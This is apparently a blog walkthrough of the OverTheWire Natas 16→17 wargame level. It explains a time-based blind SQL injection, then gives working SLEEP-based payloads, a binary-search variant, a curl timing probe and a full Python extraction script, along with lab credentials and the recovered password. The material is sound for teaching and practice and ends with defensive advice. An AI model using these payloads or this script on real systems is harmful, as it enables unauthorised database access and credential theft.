---
title: "OverTheWire Natas — Level 16 → 17"
description: "A step by step tutorial for OverTheWire Natas Level 16 → 17."
pubDate: "2024-03-22"
slug: "overTheWire-Natas-Level-16-to-17"
category: "Web"
series: "natas"
seriesOrder: 17
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "sql-injection", "automation"]
officialUrl: "https://overthewire.org/wargames/natas/natas17.html"
comments: true
readingTime: 5
---

## Login

URL: <http://natas17.natas.labs.overthewire.org>  
Credentials: **natas17:EqjHJbo7LFNb8vwhHb9s75hokh5TF0OC**

```bash
# Using curl (optional):
curl -u natas17:EqjHJbo7LFNb8vwhHb9s75hokh5TF0OC \
  http://natas17.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-16-to-17/homepage.jpg)

---

## Task

On the surface this looks identical to Natas 15, except the server strips away even the 1-bit text feedback. Whether a user exists or not, the HTTP body and status code look identical. When an application swallows both errors and output, the only remaining side channel is **wall-clock time** — making this a **time-based blind SQL injection**.

---

## How Time-Based Blind SQLi Works

Here is the relevant query flow on the backend:

```php
if (array_key_exists("username", $_REQUEST)) {
  $link = mysql_connect('localhost','natas17','<censored>');
  mysql_select_db('natas17', $link);

  $query = "SELECT * from users where username=\"".$_REQUEST["username"]."\"";
  $res = mysql_query($query, $link);

  // No success/fail text is echoed
}
```

Because the legacy `mysql_query()` call in PHP blocks synchronously on the database socket until MySQL finishes evaluating the query and returns a result handle, any artificial delay inside MySQL directly stalls the HTTP response:

```text
Payload: natas18" AND password LIKE BINARY "<prefix>%" AND SLEEP(5)-- 

Case A (wrong guess):
  MySQL checks username="natas18" (1 row) ──▶ LIKE BINARY fails ──▶ short-circuit!
  SLEEP(5) is never called ──▶ HTTP response returns in ~50 ms

Case B (right guess):
  MySQL checks username="natas18" (1 row) ──▶ LIKE BINARY matches ──▶ SLEEP(5) runs
  PHP waits on mysql_query() ──▶ HTTP response arrives after ~5.0 s
```

Two details are critical so you don't accidentally DoS the database or break the syntax:

1. **Always use `AND SLEEP(5)`, never `OR SLEEP(5)`:** MySQL evaluates `WHERE` predicates per candidate row. With `AND`, `username="natas18"` narrows the scan to a single row, and `SLEEP(5)` only fires if `password LIKE BINARY ...` is true on that row. With `OR`, MySQL runs `SLEEP(5)` on *every* row in `users` — turning a 5-second pause into `N × 5` seconds and potentially hitting PHP's `max_execution_time`.
2. **Trailing space after `--`:** Unlike PostgreSQL or SQLite, MySQL requires `--` comments to be followed by whitespace (a space, tab, or newline) to be recognized as comments (`-- `). Leaving off that trailing space produces a syntax error and silent fast failures. (Alternatively, `#` needs no trailing space, though remember to URL-encode it as `%23` if testing via GET query strings.)
3. **`SLEEP()` vs `BENCHMARK()`:** Older MySQL blind payloads sometimes used `BENCHMARK(5000000, SHA1('a'))` to burn CPU cycles as a delay. `SLEEP()` is far cleaner because it yields the thread cleanly without spiking server CPU — which keeps timing consistent and avoids starving a shared lab box.

---

## Solution

### Step 1: Craft the injection

We probe with `LIKE BINARY "<prefix>%"` so MySQL performs a byte-level **case-sensitive** check instead of its default case-insensitive collation:

```sql
natas18" AND password LIKE BINARY "<prefix>%" AND SLEEP(5)-- 
```

### Step 2: Automate with Python (robust timing)

```python
import requests, time, sys
from string import ascii_lowercase, ascii_uppercase, digits

URL = "http://natas17.natas.labs.overthewire.org/"
AUTH = ("natas17", "EqjHJbo7LFNb8vwhHb9s75hokh5TF0OC")
CHARSET = ascii_lowercase + ascii_uppercase + digits

SLEEP_SEC = 5          # what we ask MySQL to sleep
THRESHOLD = 2.5        # treat responses slower than this as TRUE
TIMEOUT = 8

s = requests.Session()
s.auth = AUTH

password = ""
while len(password) < 32:
    for ch in CHARSET:
        prefix = password + ch
        payload = {
            "username": f'natas18" AND password LIKE BINARY "{prefix}%" AND SLEEP({SLEEP_SEC})-- '
        }
        t0 = time.perf_counter()
        try:
            r = s.post(URL, data=payload, timeout=TIMEOUT)
        except requests.Timeout:
            # definite sleep ⇒ TRUE
            sys.stdout.write(ch); sys.stdout.flush()
            password += ch
            break
        dt = time.perf_counter() - t0

        if dt > THRESHOLD:
            sys.stdout.write(ch); sys.stdout.flush()
            password += ch
            break
print("\nRecovered password:", password)
```

Why the timing structure is written this way:

* `time.perf_counter()` uses a monotonic high-resolution clock immune to system-clock jumps, measuring the entire round-trip latency (`s.post` waits until headers and body arrive, unlike naive header-only timers).
* Catching `requests.Timeout` ensures that if server congestion pushes a 5-second sleep past 8 seconds, the script treats the timeout as a confirmed `TRUE` hit rather than crashing mid-run. Note that keeping `TIMEOUT` comfortably above `SLEEP_SEC` is good manners too: if you abort a client socket early, MySQL may still hold the sleeping worker thread until `SLEEP()` finishes.
* Using `BINARY` avoids false positives where `'a'` matches `'A'`, and setting `THRESHOLD = 2.5` leaves plenty of headroom above normal 50–200 ms network latency while staying well below `SLEEP_SEC = 5`.

![run](/assets/images/natas/level-16-to-17/run.jpg)

---

## Faster Extraction & Quick `curl` Probing

Before committing to a multi-minute Python run, verify the timing oracle with `curl`'s `-w` timing format:

```bash
curl -s -o /dev/null -w "Elapsed: %{time_total}s\n" \
  -u natas17:EqjHJbo7LFNb8vwhHb9s75hokh5TF0OC \
  --data-urlencode 'username=natas18" AND SLEEP(5)-- ' \
  http://natas17.natas.labs.overthewire.org/
```

If that prints `~5.0s`, the injection path is solid.

For faster extraction on larger secrets, swap the linear 62-character loop for **binary search** over `ASCII(SUBSTRING(password, pos, 1))` using MySQL's `IF()`:

```sql
natas18" AND IF(ASCII(SUBSTRING(password, 1, 1)) > 85, SLEEP(3), 0)-- 
```

Since printable alphanumeric ASCII sits between `48` (`'0'`) and `122` (`'z'`), each character resolves in `⌈log₂(75)⌉ = 7` probes — dropping the worst-case request count from ~1,000 probes down to `7 × 32 = 224` probes. When using binary search over noisy links, re-check any slow midpoint hit once before narrowing the interval so one random latency spike can't corrupt the rest of that character.

---

## Password

**Found on my run:**

```
6OG1PbKdVjyBlpxgD4DDbRG6ZLlCGgCJ
```

Use this to log in to **natas18**.

---

### Troubleshooting

* **Every single probe returns in < 0.2s?** → Make sure the trailing space after `-- ` wasn't stripped when copying the payload, and verify double quotes aren't escaped.
* **Random slow spikes triggering wrong characters?** → Shared lab instances get busy; bump `SLEEP_SEC` to `6`, `THRESHOLD` to `3.5`, or re-verify each candidate hit with a second confirmation probe before accepting it.
* **Script cuts off mid-run?** → Re-run with `password = "<already_found_prefix>"` hardcoded so you resume immediately from the last recovered character.

---

## Real-World Takeaway

Silencing errors and returning identical HTTP responses does not protect a vulnerable query — execution time itself leaks truth values across the wire. Parameterized queries (`PDO` / `mysqli` prepared statements) close the injection entirely by separating SQL syntax from user parameters. As defense-in-depth, modern MySQL/MariaDB setups can also enforce per-query timeouts (`MAX_EXECUTION_TIME`) and flag unusual `SLEEP()`/`BENCHMARK()` calls in database audit logs, though input parameterization remains the only complete fix.

---

**Boom 🎉** You just executed a **time-based blind SQL injection** and extracted the next password. On to **natas18**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
